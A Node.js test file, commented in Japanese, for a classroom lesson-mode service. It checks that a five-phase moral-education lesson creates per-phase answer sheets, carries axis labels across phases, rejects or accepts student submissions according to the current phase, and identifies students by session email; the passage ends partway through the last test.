/**
 * 授業モード (native 入力) のテスト。
 *
 * Why: このモードの肝は「フェーズが画面の権能を決める」ことなので、UI で入力欄を
 *      隠しているかどうかではなく、サーバが投稿を受理/拒否する条件を pin する。
 *      画面が壊れても、議論中に投稿が通ることはない、という保証をここで作る。
 */
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');
const { gasResponseStubs } = require('./_helpers.cjs');

const LESSON_SOURCE = fs.readFileSync(path.resolve(__dirname, '../src/LessonService.js'), 'utf8');
// extractHighlight (回答シートの HIGHLIGHT 読み) は ReactionService の実物を使う (ボードと同じ読み方)。
const REACTION_SOURCE = fs.readFileSync(path.resolve(__dirname, '../src/ReactionService.js'), 'utf8');

// 汎用の in-memory シート。1-based row/col。
function createSheet(headers, name) {
  const data = [headers.slice()];
  return {
    _name: name || 'sheet',
    _data: data,
    getName: () => name || 'sheet',
    setName: (n) => { name = n; return this; },
    getLastRow: () => data.length,
    getLastColumn: () => headers.length,
    getRange: (row, col, numRows, numCols) => {
      const r = row - 1, c = col - 1;
      const rows = numRows || 1, cols = numCols || 1;
      return {
        getValues: () => {
          const out = [];
          for (let i = 0; i < rows; i++) {
            const src = data[r + i] || [];
            out.push(src.slice(c, c + cols));
          }
          return out;
        },
        setValues: (vs) => {
          for (let i = 0; i < vs.length; i++) {
            if (!data[r + i]) data[r + i] = [];
            for (let j = 0; j < vs[i].length; j++) data[r + i][c + j] = vs[i][j];
          }
        },
        setValue: (v) => { if (!data[r]) data[r] = []; data[r][c] = v; }
      };
    },
    getDataRange: () => ({ getValues: () => data.map((r) => r.slice()) }),
    appendRow: (row) => { data.push(row.slice()); },
    deleteRow: (i) => { data.splice(i - 1, 1); },
    deleteRows: (i, n) => { data.splice(i - 1, n); },
    createTextFinder: (query) => ({
      matchEntireCell: () => ({
        findNext: () => {
          for (let i = 1; i < data.length; i++) {
            for (let j = 0; j < data[i].length; j++) {
              if (data[i][j] === query) return { getRow: () => i + 1, getColumn: () => j + 1 };
            }
          }
          return null;
        },
        findAll: () => []
      })
    })
  };
}

const LESSONS_HEADERS = ['lessonId', 'userId', 'name', 'state', 'createdAt', 'startedAt', 'endedAt', 'schemaVersion', 'sizeBytes', 'etag', 'lessonJson'];
const RESPONSES_HEADERS = ['lessonId', 'phaseIndex', 'rowIndex', 'timestamp', 'class', 'answer', 'reason', 'numericX', 'numericY'];

function loadContext(overrides = {}) {
  const lessonsSheet = createSheet(LESSONS_HEADERS, 'lessons');
  const responsesSheet = createSheet(RESPONSES_HEADERS, 'lesson_responses');
  // native 回答スプレッドシート (授業に 1 つ、フェーズごとに 1 シート)。
  const nativeSheets = new Map();
  const editorsAdded = [];
  const cacheBumps = [];
  // ボードの data version (DataApis の bump/get と同じ働き)。回答シートの行 cache の key に入る。
  const boardVersions = new Map();
  const boardConfig = {};
  let uuidCounter = 0;
  let currentEmail = overrides.currentEmail || 'teacher@example.com';

  const nativeSs = {
    getId: () => 'native_ss_1',
    getSheets: () => Array.from(nativeSheets.values()),
    addEditor: (email) => { editorsAdded.push(email); },
    getSheetByName: (n) => nativeSheets.get(n) || null,
    deleteSheet: (sh) => { for (const [k, v] of nativeSheets) if (v === sh) nativeSheets.delete(k); },
    insertSheet: (n) => {
      const s = createSheet([], n);
      s._data.length = 0;  // header は呼び出し側が appendRow する
      nativeSheets.set(n, s);
      return s;
    }
  };

  const context = {
    console: { log: () => {}, warn: () => {}, error: () => {} },
    ...gasResponseStubs(),
    openDatabase: () => ({
      getSheetByName: (name) => name === 'lessons' ? lessonsSheet
        : name === 'lesson_responses' ? responsesSheet : null,
      getSheets: () => [{ getName: () => 'lessons' }, { getName: () => 'lesson_responses' }]
    }),
    SpreadsheetApp: {
      openById: (id) => id === 'native_ss_1' ? nativeSs
        : ({ getSheetByName: (name) => name === 'lessons' ? lessonsSheet : null }),
      create: () => nativeSs
    },
    // 本物の openSpreadsheet は { spreadsheet, getSheet(name) } を返す。
    //   偽物が中身を直接返していたため、getSheetByName 誤用が本番まで素通りした。
    openSpreadsheet: overrides.openSpreadsheet || (() => ({
      spreadsheet: nativeSs,
      getSheet: (name) => nativeSs.getSheetByName(name)
    })),
    bumpBoardDataVersion_: (uid) => { cacheBumps.push(uid); boardVersions.set(uid, (boardVersions.get(uid) || 0) + 1); },
    getBoardDataVersion_: (uid) => String(boardVersions.get(uid) || 0),
    LESSONS_SHEET_HEADERS: LESSONS_HEADERS,
    LESSON_RESPONSES_SHEET_HEADERS: RESPONSES_HEADERS,
    deepClone: (v) => (v === null || v === undefined) ? v : JSON.parse(JSON.stringify(v)),
    // 先生のスプレッドシート (DB) に授業の回答シートも入る。テストでは回答シートの入れ物と同じものにする。
    getCachedProperty_: (k) => k === 'DATABASE_SPREADSHEET_ID' ? 'native_ss_1' : null,
    getCurrentEmail: () => currentEmail,
    isAdministrator: (email) => email === 'admin@example.com',
    findUserByEmail_: (email) => (email === 'teacher@example.com')
      ? { userId: 'u1', userEmail: email } : { userId: 'stu', userEmail: email },
    findUserById_: (id) => id === 'u1' ? { userId: 'u1', userEmail: 'teacher@example.com' } : null,
    createTemplateForm: () => ({ success: true, formId: 'f1', formUrl: 'https://forms.example/1', spreadsheetId: 'ss1', sheetName: 'フォームの回答 1' }),
    // ボードの config は patch を積んで持つ (どの授業がボードにつながっているかを LessonService が読む)。
    applyConfigPatch_: (uid, patch) => { Object.assign(boardConfig, patch); return { success: true }; },
    getUserConfig: () => ({ success: true, config: boardConfig }),
    getPublishedSheetData: () => ({ success: true, data: [] }),
    getAllUsers_: () => [],
    getConfigOrDefault: overrides.getConfigOrDefault || (() => ({})),
    ScriptApp: { getProjectTriggers: () => [], newTrigger: () => ({ timeBased: () => ({ everyDays: () => ({ atHour: () => ({ create: () => {} }) }) }) }) },
    Date: Date,
    FormApp: { openById: () => ({ setAcceptingResponses: () => {} }) },
    LockService: { getScriptLock: () => ({ tryLock: () => true, releaseLock: () => {} }) },
    Utilities: {
      getUuid: () => `uuid${++uuidCounter}aaaaaaaaaaaa`,
      computeDigest: (_a, s) => [s.length & 0xff, 0, 0, 0, 0, 0, 0, 0],
      DigestAlgorithm: { SHA_256: 'SHA_256' },
      Charset: { UTF_8: 'UTF_8' },
      newBlob: (s) => ({ getBytes: () => Buffer.from(String(s), 'utf8') })
    }
  };

  vm.createContext(context);
  vm.runInContext(LESSON_SOURCE, context, { filename: 'LessonService.js' });
  vm.runInContext(REACTION_SOURCE, context, { filename: 'ReactionService.js' });
  // 回答シートの名前は「授業名｜番号 フェーズ名」(__nativeSheetName_)。多くのテストはフェーズの
  //   見分けだけを見るので phaseN に置き換える。名前の付け方そのものは useRealSheetNames で確かめる。
  context.__realNativeSheetName_ = context.__nativeSheetName_;
  context.__nativeSheetName_ = (ss, lessonJson, phaseIdx) => `phase${phaseIdx + 1}`;

  return {
    context, lessonsSheet, responsesSheet, nativeSheets, cacheBumps, editorsAdded, boardConfig,
    setEmail: (e) => { currentEmail = e; }
  };
}

// 授業を native テンプレで開始し、active にして返す。
function startNativeLesson(h) {
  const draft = h.context.createLessonDraft('u1', 'ロレンゾの友達', 'dialogue-reconsider-5phase');
  assert.equal(draft.success, true, 'draft 作成に失敗');
  const lessonId = draft.data.lesson.lessonId;
  h.context.updateLessonDraft('u1', lessonId, 'classes', ['6年1組']);
  const started = h.context.startLesson('u1', lessonId);
  assert.equal(started.success, true, `startLesson 失敗: ${started.message}`);
  return lessonId;
}

// =====================================================================
// テンプレート / draft
// =====================================================================

test('dialogue-reconsider-5phase: 5 フェーズ + 権能が定義される', () => {
  const h = loadContext();
  const res = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  assert.equal(res.success, true);
  const phases = Array.from(res.data.lesson.lessonJson.phases);
  assert.deepEqual(phases.map(p => p.name),
    ['考える', '出会う', '議論する', 'もう一度考える', 'ふりかえる']);
  assert.deepEqual(phases.map(p => p.screenRole),
    ['input', 'browse', 'discuss', 'reinput', 'reflect']);
  assert.equal(res.data.lesson.lessonJson.inputMode, 'native');
});

test('従来テンプレは inputMode=form のまま (掲示板モードに影響しない)', () => {
  const h = loadContext();
  const res = h.context.createLessonDraft('u1', '通常授業', 'doutoku-3phase');
  assert.equal(res.data.lesson.lessonJson.inputMode, 'form');
});

// =====================================================================
// startLesson (native)
// =====================================================================

test('startLesson: native は Form を作らず、フェーズごとに回答シートを用意する', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);

  // 5 フェーズ分のシートができ、Form は 1 つも作られない。
  assert.deepEqual(Array.from(h.nativeSheets.keys()).sort(),
    ['phase1', 'phase2', 'phase3', 'phase4', 'phase5']);
  const lessonJson = JSON.parse(h.lessonsSheet._data[1][10]);
  const phases = Array.from(lessonJson.phases);
  assert.equal(phases.every(p => !p.formId), true, 'native なのに Form が作られている');
  assert.equal(phases.every(p => p.spreadsheetId === 'native_ss_1'), true);
  assert.equal(phases[0].sheetName, 'phase1');
  assert.ok(lessonId);
});

test('startLesson: 先生のスプレッドシートに足すので、共有も editor 追加もしない', () => {
  const h = loadContext();
  startNativeLesson(h);
  assert.deepEqual(Array.from(h.editorsAdded), []);
});

test('startLesson: native シートは Form 回答シートと同じ列構成で作られる', () => {
  const h = loadContext();
  startNativeLesson(h);
  // vm context の Array なので Array.from で realm を揃えてから比較する。
  const headers = Array.from(h.nativeSheets.get('phase1')._data[0]);
  assert.deepEqual(headers,
    ['タイムスタンプ', 'メールアドレス', 'クラス', '名前', '横軸', '縦軸', '理由', '加わったこと']);
});

// =====================================================================
// フェーズごとの表示データ源
// =====================================================================

test('出会うフェーズは「考える」のシートを見る (自分のシートは空なので)', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phases = lessonJson.phases;
  // startLesson 相当のシート割当を手で入れる
  for (let i = 0; i < phases.length; i++) {
    phases[i].spreadsheetId = 'native_ss_1';
    phases[i].sheetName = 'phase' + (i + 1);
  }

  const browse = h.context.__buildPhaseConfigPatch_(phases[1], lessonJson, 'l1');
  assert.equal(browse.sheetName, 'phase1', '出会うフェーズが空のシートを指している');

  const discuss = h.context.__buildPhaseConfigPatch_(phases[2], lessonJson, 'l1');
  assert.equal(discuss.sheetName, 'phase1');
});

test('ふりかえりフェーズは「もう一度考える」のシートを見る (直近の入力フェーズ)', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phases = lessonJson.phases;
  for (let i = 0; i < phases.length; i++) {
    phases[i].spreadsheetId = 'native_ss_1';
    phases[i].sheetName = 'phase' + (i + 1);
  }
  const reflect = h.context.__buildPhaseConfigPatch_(phases[4], lessonJson, 'l1');
  assert.equal(reflect.sheetName, 'phase4');
});

test('入力フェーズは自分のシートを見る', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phases = lessonJson.phases;
  for (let i = 0; i < phases.length; i++) {
    phases[i].spreadsheetId = 'native_ss_1';
    phases[i].sheetName = 'phase' + (i + 1);
  }
  assert.equal(h.context.__buildPhaseConfigPatch_(phases[0], lessonJson, 'l1').sheetName, 'phase1');
  assert.equal(h.context.__buildPhaseConfigPatch_(phases[3], lessonJson, 'l1').sheetName, 'phase4');
});

test('もう一度考えるフェーズは「考える」と同じ軸を使う (● → ★ の比較が成立する条件)', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phases = lessonJson.phases;
  for (let i = 0; i < phases.length; i++) {
    phases[i].spreadsheetId = 'native_ss_1';
    phases[i].sheetName = 'phase' + (i + 1);
  }
  // 教師は最初の入力フェーズにだけ軸を設定する
  phases[0].templateOptions = {
    xLow: '自首を勧める', xHigh: '逃がす', yLow: '迷いあり', yHigh: '迷いなし'
  };
  const reinput = h.context.__buildPhaseConfigPatch_(phases[3], lessonJson, 'l1');
  assert.deepEqual(Object.assign({}, reinput.xAxisLabels), { min: '自首を勧める', max: '逃がす' });
  assert.deepEqual(Object.assign({}, reinput.yAxisLabels), { min: '迷いあり', max: '迷いなし' });
  // データ源は自分のシート (入力フェーズなので)
  assert.equal(reinput.sheetName, 'phase4');
});

test('phase 個別に軸を設定すればそちらが優先される', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phases = lessonJson.phases;
  for (let i = 0; i < phases.length; i++) {
    phases[i].spreadsheetId = 'native_ss_1';
    phases[i].sheetName = 'phase' + (i + 1);
  }
  phases[0].templateOptions = { xLow: 'A', xHigh: 'B', yLow: 'C', yHigh: 'D' };
  phases[3].templateOptions = { xLow: 'X', xHigh: 'Y', yLow: 'Z', yHigh: 'W' };
  const reinput = h.context.__buildPhaseConfigPatch_(phases[3], lessonJson, 'l1');
  assert.deepEqual(Object.assign({}, reinput.xAxisLabels), { min: 'X', max: 'Y' });
});

test('出会うフェーズは「考える」の軸ラベルを引き継ぐ (データと軸の意味を一致させる)', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phases = lessonJson.phases;
  for (let i = 0; i < phases.length; i++) {
    phases[i].spreadsheetId = 'native_ss_1';
    phases[i].sheetName = 'phase' + (i + 1);
  }
  // 教師は「考える」にだけ軸を設定した (出会う は既定のまま)
  phases[0].templateOptions = {
    xLow: '自首を勧める', xHigh: '逃がす', yLow: '迷いあり', yHigh: '迷いなし'
  };
  const browse = h.context.__buildPhaseConfigPatch_(phases[1], lessonJson, 'l1');
  assert.deepEqual(Object.assign({}, browse.xAxisLabels), { min: '自首を勧める', max: '逃がす' });
  assert.deepEqual(Object.assign({}, browse.yAxisLabels), { min: '迷いあり', max: '迷いなし' });
});

test('軸ラベルは native phase でも config に載る (ロレンゾの軸が board に届く)', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phases = lessonJson.phases;
  phases[0].spreadsheetId = 'native_ss_1';
  phases[0].sheetName = 'phase1';
  phases[0].templateOptions = {
    xLow: '自首を勧める', xHigh: '逃がす', yLow: '迷いあり', yHigh: '迷いなし'
  };
  const patch = h.context.__buildPhaseConfigPatch_(phases[0], lessonJson, 'l1');
  assert.deepEqual(Object.assign({}, patch.xAxisLabels), { min: '自首を勧める', max: '逃がす' });
  assert.deepEqual(Object.assign({}, patch.yAxisLabels), { min: '迷いあり', max: '迷いなし' });
  assert.equal(patch.displaySettings.boardMode, 'matrix');
});

test('象限ラベルは phase に無ければ config から消す (前の授業のラベルが別の教材に漏れない)', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phases = lessonJson.phases;
  phases[0].spreadsheetId = 'native_ss_1';
  phases[0].sheetName = 'phase1';
  phases[0].templateOptions = { xLow: '自首を勧める', xHigh: '逃がす', yLow: '迷いあり', yHigh: '迷いなし' };
  const patch = h.context.__buildPhaseConfigPatch_(phases[0], lessonJson, 'l1');
  // null は applyConfigPatch_ (deepMerge_) の「キー削除」シグナル
  assert.equal(patch.matrixQuadrantLabels, null);
  assert.ok('matrixQuadrantLabels' in patch);
});

test('象限ラベルは phase の templateOptions.quadrantLabels があればそれを使う', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phases = lessonJson.phases;
  for (let i = 0; i < phases.length; i++) {
    phases[i].spreadsheetId = 'native_ss_1';
    phases[i].sheetName = 'phase' + (i + 1);
  }
  phases[0].templateOptions = {
    xLow: 'A', xHigh: 'B', yLow: 'C', yHigh: 'D',
    quadrantLabels: { hh: '甲', hl: '乙', lh: '丙', ll: '丁' }
  };
  const first = h.context.__buildPhaseConfigPatch_(phases[0], lessonJson, 'l1');
  assert.deepEqual(Object.assign({}, first.matrixQuadrantLabels), { hh: '甲', hl: '乙', lh: '丙', ll: '丁' });
  // 軸と同じく、後続フェーズは最初の入力フェーズの象限を引き継ぐ
  const browse = h.context.__buildPhaseConfigPatch_(phases[1], lessonJson, 'l1');
  assert.deepEqual(Object.assign({}, browse.matrixQuadrantLabels), { hh: '甲', hl: '乙', lh: '丙', ll: '丁' });
});

// =====================================================================
// フェーズの権能 (submitLessonAnswer)
// =====================================================================

function submitAs(h, email, payload) {
  h.setEmail(email);
  return h.context.submitLessonAnswer('u1', payload);
}

// フェーズ送りは教師の操作。直前に児童として投稿していることが多いので、
//   email を教師に戻してから呼ぶ (本番でも owner 認証が要るのと同じ)。
function advanceAsTeacher(h, lessonId, targetIndex) {
  h.setEmail('teacher@example.com');
  const res = h.context.advanceLessonPhase('u1', lessonId, null, targetIndex);
  assert.equal(res.success, true, `advanceLessonPhase 失敗: ${res.message}`);
  return res;
}

// active な授業を指す config を返す helper。
function withActiveLesson(lessonId) {
  return () => ({ activeLessonId: lessonId });
}

test('submitLessonAnswer: input フェーズでは投稿できる', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  const res = submitAs(h, 'child1@example.com', {
    lessonId, phaseIndex: 0, numericX: 4, numericY: 2,
    reason: '友達だから助けたい', class: '6年1組', name: 'はるき'
  });
  assert.equal(res.success, true, res.message);
  const rows = h.nativeSheets.get('phase1')._data;
  assert.equal(rows.length, 2);
  assert.equal(rows[1][1], 'child1@example.com');
  assert.equal(rows[1][4], 4);
  assert.equal(rows[1][5], 2);
  assert.equal(rows[1][6], '友達だから助けたい');
});

test('submitLessonAnswer: 議論フェーズは投稿を拒否する (アプリが黙る時間を構造で守る)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  // 議論フェーズ (index 2) へ
  advanceAsTeacher(h, lessonId, 2);

  const res = submitAs(h, 'child1@example.com', {
    lessonId, phaseIndex: 2, numericX: 3, numericY: 3, reason: 'あとから書く'
  });
  assert.equal(res.success, false);
  assert.match(res.message, /考えを送る時間ではありません/);
});

test('submitLessonAnswer: browse フェーズも拒否する (出会う時間は読むだけ)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  advanceAsTeacher(h, lessonId, 1);

  const res = submitAs(h, 'child1@example.com', {
    lessonId, phaseIndex: 1, numericX: 3, numericY: 3, reason: 'x'
  });
  assert.equal(res.success, false);
});

test('submitLessonAnswer: 出会うの間は、まだ送っていない児童だけ「考える」に 1 回送れる', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: '時間内に送った' });
  advanceAsTeacher(h, lessonId, 1);   // 出会う。child2 はまだ送っていない

  const late = submitAs(h, 'child2@example.com', {
    lessonId, phaseIndex: 0, numericX: 1, numericY: 5, reason: '出会うに入ってから送った'
  });
  assert.equal(late.success, true, late.message);
  assert.equal(late.data.phaseIndex, 0);
  const rows = h.nativeSheets.get('phase1')._data;
  assert.equal(rows.length, 3, '考えるのシートに足される');
  assert.equal(rows[2][1], 'child2@example.com');

  // 送ったあと (分布を見たあと) の置き直しは断る
  const again = submitAs(h, 'child2@example.com', {
    lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: '見てから変えた'
  });
  assert.equal(again.success, false);
  assert.equal(again.error, 'ALREADY_SENT');
  // 時間内に送った児童も、出会うでは置き直せない
  const early = submitAs(h, 'child1@example.com', {
    lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: '見てから変えた'
  });
  assert.equal(early.error, 'ALREADY_SENT');
  assert.equal(h.nativeSheets.get('phase1')._data[1][6], '時間内に送った');
});

test('submitLessonAnswer: 一度出会うへ進んだあと考えるへ戻しても、送ってある子は置き直せない (まだの子は送れる)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: '最初' });
  // 出会うへ進む前は置き直せる
  const before = submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 3, reason: '直した' });
  assert.equal(before.success, true, before.message);
  advanceAsTeacher(h, lessonId, 1);
  advanceAsTeacher(h, lessonId, 0);   // 考えるへ戻す
  h.setEmail('child1@example.com');
  assert.equal(h.context.__getViewerLessonPhase_('u1', { fresh: true }).replaceLocked, true);
  const again = submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 1, numericY: 1, reason: '見てから変えた' });
  assert.equal(again.success, false);
  assert.equal(again.error, 'REPLACE_LOCKED');
  assert.equal(h.nativeSheets.get('phase1')._data[1][6], '直した');
  const fresh = submitAs(h, 'child2@example.com', { lessonId, phaseIndex: 0, numericX: 2, numericY: 2, reason: 'はじめて送る' });
  assert.equal(fresh.success, true, fresh.message);
});

test('学級を切り替えたら、前の学級で出会うへ進んだ記録では置き直しを止めない (学級ごとに数え直す)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  advanceAsTeacher(h, lessonId, 1);   // 前の学級で出会うへ
  advanceAsTeacher(h, lessonId, 3);
  // 前の学級の切替は前の日 (テストは同じミリ秒に起きるので、時刻を過去にずらす)
  const prev = h.context.__findLessonById_(lessonId).lesson;
  const pj = JSON.parse(JSON.stringify(prev.lessonJson));
  pj.profileTransitions.forEach((t) => { t.ts = '2026-11-19T00:00:00.000Z'; });
  delete pj.classesChangedAt;
  h.context.__updateLessonRow_(lessonId, { lessonJson: pj });
  h.setEmail('teacher@example.com');
  const u = h.context.updateLessonDraft('u1', lessonId, 'classes', ['6年4組']);
  assert.equal(u.success, true, u.message);
  advanceAsTeacher(h, lessonId, 0);   // 次の学級の考える
  h.setEmail('child9@example.com');
  assert.equal(h.context.__getViewerLessonPhase_('u1', { fresh: true }).replaceLocked, false);
  submitAs(h, 'child9@example.com', { lessonId, phaseIndex: 0, numericX: 2, numericY: 2, reason: '最初', class: '6年4組' });
  const again = submitAs(h, 'child9@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: '直した', class: '6年4組' });
  assert.equal(again.success, true, again.message);
  // この学級で出会うへ進んで戻したら、止める
  advanceAsTeacher(h, lessonId, 1);
  advanceAsTeacher(h, lessonId, 0);
  const locked = submitAs(h, 'child9@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 4, reason: '見てから', class: '6年4組' });
  assert.equal(locked.error, 'REPLACE_LOCKED');
});

test('__getViewerLessonPhase_: 出会うへ進む前の考えるは置き直せる (replaceLocked=false)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  h.setEmail('child1@example.com');
  assert.equal(h.context.__getViewerLessonPhase_('u1', { fresh: true }).replaceLocked, false);
});

test('submitLessonAnswer: 議論に進んだら、考えるには送れない (出会うの間だけ)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  advanceAsTeacher(h, lessonId, 2);
  const res = submitAs(h, 'child2@example.com', {
    lessonId, phaseIndex: 0, numericX: 1, numericY: 5, reason: 'x'
  });
  assert.equal(res.success, false);
  assert.equal(res.error, 'PHASE_MISMATCH');
});

test('__getViewerLessonPhase_: 出会うは、送れる先として「考える」を返す (ほかのフェーズは null)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  h.setEmail('child1@example.com');
  assert.equal(h.context.__getViewerLessonPhase_('u1', { fresh: true }).lateInput, null);
  advanceAsTeacher(h, lessonId, 1);
  h.setEmail('child1@example.com');
  const browse = h.context.__getViewerLessonPhase_('u1', { fresh: true });
  assert.equal(browse.lateInput.phaseIndex, 0);
  assert.equal(browse.lateInput.phaseName, '考える');
  advanceAsTeacher(h, lessonId, 2);
  h.setEmail('child1@example.com');
  assert.equal(h.context.__getViewerLessonPhase_('u1', { fresh: true }).lateInput, null);
});

test('submitLessonAnswer: フェーズがズレた投稿は PHASE_CHANGED で弾く', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  advanceAsTeacher(h, lessonId, 3);  // reinput へ

  // 児童の画面はまだ phase 0 のつもりで送ってくる
  const res = submitAs(h, 'child1@example.com', {
    lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: 'x'
  });
  assert.equal(res.success, false);
  assert.match(res.message, /PHASE_CHANGED/);
});

test('submitLessonAnswer: 同一フェーズ内の再投稿は行を更新する (置き直しを許す)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: '最初' });
  const res2 = submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 2, numericY: 4, reason: 'やっぱりこう' });

  assert.equal(res2.success, true);
  assert.equal(res2.data.updated, true);
  const rows = h.nativeSheets.get('phase1')._data;
  assert.equal(rows.length, 2, '行が増えている (更新でなく追記された)');
  assert.equal(rows[1][6], 'やっぱりこう');
});

test('submitLessonAnswer: 別の児童は別行になる', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: 'A' });
  submitAs(h, 'child2@example.com', { lessonId, phaseIndex: 0, numericX: 1, numericY: 5, reason: 'B' });
  assert.equal(h.nativeSheets.get('phase1')._data.length, 3);
});

test('submitLessonAnswer: 児童の同定は payload ではなく Session の email で行う', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  // 他人になりすまそうとする payload を送っても、記録されるのは実際の Session email。
  const res = submitAs(h, 'child1@example.com', {
    lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: 'x',
    email: 'victim@example.com', userEmail: 'victim@example.com'
  });
  assert.equal(res.success, true);
  assert.equal(h.nativeSheets.get('phase1')._data[1][1], 'child1@example.com');
});

test('submitLessonAnswer: 理由が空なら拒否 (座標だけの投稿を作らない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  const res = submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: '   ' });
  assert.equal(res.success, false);
  assert.match(res.message, /理由/);
});

test('submitLessonAnswer: 尺度の範囲外は拒否', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  assert.equal(submitAs(h, 'c@example.com', { lessonId, phaseIndex: 0, numericX: 9, numericY: 3, reason: 'x' }).success, false);
  assert.equal(submitAs(h, 'c@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 0, reason: 'x' }).success, false);
  assert.equal(submitAs(h, 'c@example.com', { lessonId, phaseIndex: 0, numericX: 'あ', numericY: 3, reason: 'x' }).success, false);
});

test('submitLessonAnswer: 長すぎるテキストは切り詰める', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  submitAs(h, 'c@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: 'あ'.repeat(900) });
  assert.equal(h.nativeSheets.get('phase1')._data[1][6].length, 500);
});

test('submitLessonAnswer: 投稿で board cache を落とす (他の児童の画面に届く)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  submitAs(h, 'c@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: 'x' });
  assert.deepEqual(h.cacheBumps, ['u1']);
});

test('submitLessonAnswer: 授業が active でなければ拒否', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  h.context.endLesson('u1', lessonId);

  const res = submitAs(h, 'c@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: 'x' });
  assert.equal(res.success, false);
});

// =====================================================================
// フェーズ配信 (__getViewerLessonPhase_)
// =====================================================================

test('__getViewerLessonPhase_: 児童には現在フェーズだけを返す (未来の問いは見せない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  const info = h.context.__getViewerLessonPhase_('u1');
  assert.equal(info.phaseIndex, 0);
  assert.equal(info.screenRole, 'input');
  assert.equal(info.phaseName, '考える');
  assert.equal(info.phaseCount, 5);
  // 全フェーズの一覧は含まれない
  assert.equal(info.phases, undefined);
});

test('__getViewerLessonPhase_: 児童は公開ボード経路 (findPublishedBoardOwner_) で config を読む', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  const calls = [];
